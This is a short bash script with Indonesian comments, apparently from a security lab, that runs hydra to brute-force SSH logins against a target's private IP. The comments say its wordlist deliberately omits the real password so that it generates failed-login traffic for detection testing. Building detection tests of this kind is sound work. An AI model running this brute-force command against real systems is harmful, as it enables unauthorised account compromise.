#!/bin/bash
# Dijalankan DI ATTACKER (lewat SSM). Brute force SSH ke target via IP privat.
# Memakai daftar kata umum /opt/attack/passwords.txt yang TIDAK memuat password benar
# target. Tujuannya membentuk pola banyak koneksi SSH gagal, bukan membobol akun.
# Pemakaian: session_bruteforce.sh <ip_privat_target> [user]
set -euo pipefail

TARGET="${1:?ip privat target}"
USER="${2:-testuser}"
LIST="/opt/attack/passwords.txt"

echo "Sesi BRUTE FORCE SSH -> $TARGET (user=$USER)"
# -t 4 membatasi paralelisme agar tetap moderat.
hydra -l "$USER" -P "$LIST" -t 4 -f "ssh://${TARGET}" || true
echo "Sesi BRUTE FORCE selesai (kegagalan login adalah hasil yang diharapkan)."
